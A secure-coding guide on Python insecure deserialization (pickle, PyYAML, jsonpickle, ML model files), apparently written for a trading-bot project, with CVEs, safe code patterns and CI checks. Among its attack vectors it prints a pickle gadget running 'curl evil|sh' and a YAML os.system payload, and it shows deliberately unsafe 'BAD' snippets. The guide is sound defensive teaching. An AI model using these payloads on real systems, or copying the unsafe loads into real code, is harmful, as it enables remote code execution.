# Python Insecure Deserialization

> **Category**: python-backend-security · **Stack**: Python · **OWASP/CWE**: CWE-502 (Deserialization of Untrusted Data), CWE-94 (Code Injection), OWASP A08:2021 Software and Data Integrity Failures · **Severity**: Critical · **Investing-relevance**: The Python CLI caches `portfolio_state.json` and ingests payloads from Telegram/X/TruthSocial/Alpaca; any pickle/YAML/jsonpickle path on that data is direct RCE on the trading host.

## Profile

### What It Is

Insecure deserialization is the act of reconstructing an in-memory object from a byte stream that an attacker can influence, using a deserializer that can execute code or instantiate arbitrary types during the load. In Python the canonical offenders are `pickle`, `marshal`, and `shelve` (which is pickle on disk), `PyYAML`'s `yaml.load()` without a safe loader, and `jsonpickle`. The danger is not a bug — for `pickle` it is documented, intended behavior: a pickle stream is a small stack-based program, and the `__reduce__` protocol lets any object specify a callable plus arguments to run at load time. Feed it `os.system` and a command and you have arbitrary code execution.

The mental model that matters: deserialization of untrusted input is **remote code execution by design**, not a data-parsing operation. "Untrusted" means anything you did not produce and integrity-protect yourself — request bodies, cache entries, message-queue payloads, files on shared storage, cookies, and third-party API responses all qualify.

### Why It Matters (impact / blast radius)

A single `pickle.loads()` on attacker-controlled bytes yields code execution with the privileges of the Python process — typically full access to environment variables, mounted secrets, the local filesystem, and the network. For a backend that holds a Supabase `service_role` key or broker credentials, that is game over: the attacker can read every secret, bypass RLS, place trades, or pivot laterally. Because the payload runs *before* your application logic ever sees a "validated" object, no amount of downstream input validation helps — the compromise happens inside the deserializer.

Blast radius scales with where the deserialized data flows from. A pickle cache shared across processes turns one poisoned entry into persistent RCE for every reader. A YAML config endpoint turns a config upload into shell access. Severity is Critical and the exploit is reliable, deterministic, and trivially weaponized (public gadget chains exist).

### Where It Appears (affected stacks/components)

- **Caching / session stores**: pickling objects into Redis, Memcached, files, or `shelve` DBs and reading them back.
- **Task queues**: Celery historically defaulted to the `pickle` serializer; any broker an attacker can write to becomes an RCE channel.
- **Config and data loaders**: `yaml.load()` on user-supplied YAML, `jsonpickle.decode()` on API payloads, `np.load(..., allow_pickle=True)` on `.npy`/`.npz` files, `pandas.read_pickle()`, `joblib.load()`, and `torch.load()` on downloaded model files.
- **Inter-service messaging**: pickled payloads over HTTP, gRPC, Kafka, or webhooks.
- **The investing project specifically**: `portfolio_state.json` (JSON today — keep it that way), any future caching of scraped social/financial feeds, and ML model artifacts loaded via joblib/torch.

### Key References (OWASP/CWE/CVE IDs)

- **CWE-502**: Deserialization of Untrusted Data (the core weakness).
- **CWE-94**: Improper Control of Generation of Code (the RCE outcome).
- **OWASP A08:2021** Software and Data Integrity Failures; in the 2025 Top 10 this maps under integrity/injection concerns — always parameterize and integrity-check.
- **CVE-2017-18342**: `yaml.load()` permits arbitrary code execution; PyYAML 5.1 deprecated the unsafe default, added a warning, and introduced `FullLoader`.
- **CVE-2020-1747** and follow-up **CVE-2020-14343**: `FullLoader` / `yaml.full_load()` RCE via `python/object/new`; the first fix was incomplete, fully fixed in **PyYAML 5.4**.

## Attack Surface & Techniques

### Attack Vectors

1. **Pickle `__reduce__` gadget**: the attacker crafts an object whose `__reduce__` returns `(os.system, ("curl evil|sh",))`. `pickle.loads()` executes it. `marshal` and `shelve` are equivalent attack surfaces.
2. **YAML object instantiation**: `yaml.load(payload)` with the default/unsafe loader processes `!!python/object/apply:os.system ["id"]` (or `python/object/new` on older `FullLoader`) to run code.
3. **jsonpickle type confusion**: `jsonpickle.decode()` honors a `py/object` key that names a class to instantiate, plus `py/reduce`, reaching the same `__reduce__` execution path from plain JSON-looking text.
4. **Cache / queue poisoning**: an attacker who can write to Redis, a shared file, or a broker plants a malicious blob that fires when any worker deserializes it — no direct request needed.
5. **ML artifact trojans**: `torch.load`, `joblib.load`, `pickle`-backed `np.load(allow_pickle=True)`, and `pandas.read_pickle()` execute embedded gadgets when loading a model/dataset pulled from an untrusted source (a real and growing supply-chain vector).
6. **Trust-boundary confusion**: developers sign or validate the *outer* envelope but pickle the *inner* payload, or assume "it's only internal services" while a compromised service or SSRF lets an attacker reach the deserializer.

### Real-World Examples / CVEs

- **PyYAML `yaml.load`** — **CVE-2017-18342**. The unsafe default loader allowed `!!python/object/apply` RCE. PyYAML 5.1 deprecated calling `yaml.load()` without an explicit `Loader=`, emitted a warning, and added `FullLoader`. Mitigation: `yaml.safe_load()`.
- **PyYAML `FullLoader` / `full_load`** — **CVE-2020-1747**, with an incomplete fix tracked as **CVE-2020-14343**. `FullLoader` still permitted RCE via `python/object/new`; this was only fully resolved in **PyYAML 5.4**. Lesson: `FullLoader` was never a safe choice for untrusted input — use `safe_load`.
- **`pickle` itself** — no CVE, because it is documented behavior. The Python docs explicitly warn: "The pickle module is not secure. Only unpickle data you trust." Public tools generate working `pickle` RCE payloads in one line.
- **Celery pickle serializer** — historically the default `CELERY_TASK_SERIALIZER` was `pickle`, making any writable broker an RCE channel. Modern Celery defaults to `json`; if you flip it back to pickle on an exposed broker you reintroduce the hole.

### Threat Model (who, what, severity)

- **Who**: any actor who can place bytes into a deserialization sink — an unauthenticated HTTP client hitting an endpoint, a user uploading a file/model, an attacker with write access to a cache/queue, or a malicious/typosquatted dependency shipping a poisoned artifact.
- **What**: arbitrary code execution in the worker process, leading to secret theft (env vars, service_role key, broker creds), data tampering, lateral movement, and persistence via poisoned cache entries.
- **Severity**: **Critical** when the deserializer touches any external input. Exploitation is deterministic and requires no auth bypass once the sink is reachable. The only safe assumption is that every byte you feed a code-capable deserializer is hostile.

## Mitigations

### Primary Defenses

- [ ] **Never `pickle.loads`/`marshal.loads`/`shelve` untrusted data.** Treat these as RCE primitives, full stop.
- [ ] **Always use `yaml.safe_load()`** (or `SafeLoader`); ban bare `yaml.load()` and `FullLoader` for any external input.
- [ ] **Prefer data-only formats**: `json` for human-readable, `msgpack`/`cbor2` for binary — none of which can instantiate arbitrary types.
- [ ] **Validate structure after parsing** with Pydantic/`jsonschema`; parsing to a `dict` is not validation.
- [ ] **If pickle is unavoidable between trusted parties, HMAC-sign it** and verify the signature with a constant-time compare *before* deserializing.
- [ ] **Never load `pickle`-backed ML artifacts from untrusted sources**; pin and hash model files, prefer safetensors.
- [ ] **Pin PyYAML >= 5.4** (and keep it patched) so the historic loader CVEs are closed even if a `safe_load` is missed.
- [ ] **Ban `jsonpickle` on untrusted input**; it is pickle's RCE wearing a JSON costume.

### Secure Code Patterns

Pickle on untrusted bytes — do not do this:

```python
import pickle

# BAD: pickle.loads on attacker-controlled bytes is remote code execution.
# A crafted payload's __reduce__ runs os.system() during the load, before
# any of your validation logic executes.
def load_state(blob: bytes) -> dict:
    return pickle.loads(blob)  # RCE by design
```

Use JSON plus schema validation instead:

```python
import json
from pydantic import BaseModel, field_validator

class PortfolioState(BaseModel):
    cash: float
    positions: dict[str, int]

    @field_validator("cash")
    @classmethod
    def non_negative(cls, v: float) -> float:
        if v < 0:
            raise ValueError("cash cannot be negative")
        return v

# GOOD: json.loads cannot instantiate arbitrary types; Pydantic enforces shape.
def load_state(blob: bytes) -> PortfolioState:
    data = json.loads(blob)            # data-only, no code execution
    return PortfolioState.model_validate(data)
```

YAML — the single most common mistake:

```python
import yaml

# BAD: yaml.load with the unsafe/default or FullLoader processes
# !!python/object/apply and executes code (CVE-2017-18342 / CVE-2020-14343).
config = yaml.load(open("user_config.yaml"))            # RCE
config = yaml.load(stream, Loader=yaml.FullLoader)      # also unsafe pre-5.4
```

```python
import yaml

# GOOD: safe_load only emits plain Python scalars/containers — no object construction.
config = yaml.safe_load(open("user_config.yaml"))
```

If you genuinely must pass pickled objects between two services you control, sign them:

```python
import hashlib
import hmac
import os
import pickle

_KEY = os.environ["PICKLE_SIGNING_KEY"].encode()  # 32+ random bytes from env

def dump_signed(obj: object) -> bytes:
    body = pickle.dumps(obj, protocol=pickle.HIGHEST_PROTOCOL)
    sig = hmac.new(_KEY, body, hashlib.sha256).digest()
    return sig + body  # 32-byte tag prefix

# GOOD: verify the HMAC with a constant-time compare BEFORE unpickling.
# An attacker without the key cannot forge a payload that reaches pickle.loads.
def load_signed(blob: bytes) -> object:
    sig, body = blob[:32], blob[32:]
    expected = hmac.new(_KEY, body, hashlib.sha256).digest()
    if not hmac.compare_digest(sig, expected):
        raise ValueError("bad signature — refusing to deserialize")
    return pickle.loads(body)
```

Binary alternative with schema enforcement:

```python
import msgpack
from pydantic import BaseModel

class Event(BaseModel):
    symbol: str
    qty: int

# GOOD: msgpack with raw=False decodes only primitives/containers; validate after.
def decode_event(blob: bytes) -> Event:
    raw = msgpack.unpackb(blob, raw=False, strict_map_key=True)
    return Event.model_validate(raw)
```

### Defense in Depth

- **Restrict pickle when truly forced**: subclass `pickle.Unpickler` and override `find_class()` to allowlist a tiny set of safe classes, raising `UnpicklingError` for anything else. This narrows but does not eliminate risk — signing is still preferred.
- **Sandbox the loader**: run deserialization in a low-privilege subprocess/container with no secrets in its env, a read-only filesystem, and no outbound network. The investing host runs under launchd — give the worker its own restricted service account, not your shell environment.
- **Integrity-protect at rest and in transit**: HMAC or AEAD on cache/queue payloads so a writable Redis/broker cannot be used to inject objects.
- **Pin and hash dependencies and model files**: `pip-audit` for advisories, hashed requirements, and prefer `safetensors` over pickle-backed checkpoints.

### Detection & Monitoring

- **Static analysis**: `bandit` flags `pickle`/`marshal` use (B301/B403), `yaml.load` without `SafeLoader` (B506), and `jsonpickle`. Wire it into CI and fail the build.
- **Grep gates**: a CI step that greps for `pickle.load`, `yaml.load(` (without `safe`), `jsonpickle`, `allow_pickle=True`, and `read_pickle` catches regressions cheaply.
- **Dependency posture**: `pip-audit` (PyPA / Trail of Bits) and `safety` surface vulnerable PyYAML/jsonpickle versions.
- **Runtime signals**: alert on deserialization workers spawning subprocesses, making unexpected outbound connections, or reading secret files — classic post-exploitation behavior.

## How to Apply

### Decision Checklist

1. **Do you control both ends and is the data integrity-protected?** If not, you may not use pickle/marshal/shelve/jsonpickle. No exceptions.
2. **Is the format meant to be human-edited?** Use JSON or `safe_load` YAML — never plain `yaml.load`.
3. **Is it high-volume binary between your own services?** Use msgpack/cbor2 with a schema, and sign if it traverses an attacker-reachable medium.
4. **Are you loading an ML model or dataset?** Confirm the source is trusted and pinned/hashed; prefer safetensors; never `torch.load`/`joblib.load`/`np.load(allow_pickle=True)` on downloads.
5. **After parsing, do you validate the shape?** Run every payload through Pydantic/jsonschema before use.
6. **Did you constant-time-verify any signature before deserializing?** Verification must happen *before* the `loads` call, not after.

### Common Mistakes

1. **Believing `FullLoader` is safe.** It is not (CVE-2020-1747 / CVE-2020-14343). Use `safe_load`.
2. **Validating after unpickling.** The code already ran during `loads`; validation is too late.
3. **Signing the envelope but pickling the payload.** The signature protects the wrong layer.
4. **"It's only internal traffic."** SSRF, a compromised neighbor service, or a writable cache turns "internal" into "attacker-controlled."
5. **Using `jsonpickle` because it looks like JSON.** It honors `py/object`/`py/reduce` and is as dangerous as pickle.
6. **`np.load(allow_pickle=True)` / `pandas.read_pickle()` on downloaded files.** Both execute embedded gadgets.
7. **Reusing your app's main secret as the signing key, or comparing signatures with `==`.** Use a dedicated key from env and `hmac.compare_digest`.

### Integration with Other Topics

- **21-python-injection** — same untrusted-input discipline; deserialization is injection at the object layer.
- **23-python-ssti-eval-cmdinjection** — both reach RCE through Python's introspection/object model; treat user data as data, never code.
- **39-secrets-management / 40-dependency-supply-chain** — pin PyYAML >= 5.4, hash model artifacts, run `pip-audit`/`bandit`.
- **36-jwt-security** — the same HMAC constant-time-verify-before-trust pattern applies to signed serialized blobs.
- **53-security-testing-sast** — wire `bandit` (B301/B403/B506) and grep gates into CI.
- **52-securing-vibecoded-checklist** — AI-generated code frequently emits `pickle.loads`/`yaml.load`; flag these in review.

## Resources

### Essential Reading

- Python docs — `pickle` module security warning ("never unpickle data from an untrusted source").
- PyYAML wiki — "yaml.load(input) Deprecation" (https://github.com/yaml/pyyaml/wiki/PyYAML-yaml.load(input)-Deprecation).
- OWASP — Deserialization Cheat Sheet and A08:2021 Software and Data Integrity Failures.
- CWE-502 — Deserialization of Untrusted Data (https://cwe.mitre.org/data/definitions/502.html).

### Online Resources

- NVD: CVE-2017-18342, CVE-2020-1747, CVE-2020-14343 (https://nvd.nist.gov/vuln/detail/CVE-2020-14343).
- Bandit docs — checks B301 (pickle), B403 (import pickle), B506 (yaml_load).
- `pip-audit` (https://github.com/pypa/pip-audit) and `safety` for dependency advisories.
- Hugging Face `safetensors` — pickle-free model serialization.

### Practice Exercises

1. Build a malicious pickle with a `__reduce__` that runs `id` in a throwaway VM, load it, and watch the command fire — internalize that `loads` *is* execution.
2. Take a `yaml.load()` call, exploit it with `!!python/object/apply`, then fix it with `safe_load` and confirm the payload becomes inert.
3. Implement and unit-test the HMAC sign/verify wrapper above; assert that a tampered byte raises before `pickle.loads` is reached.
4. Add `bandit` plus a grep gate to a CI pipeline and prove it fails a PR that introduces `yaml.load(` or `pickle.loads`.
5. Migrate a pickle-based cache to msgpack + Pydantic and measure the size/safety trade-off.
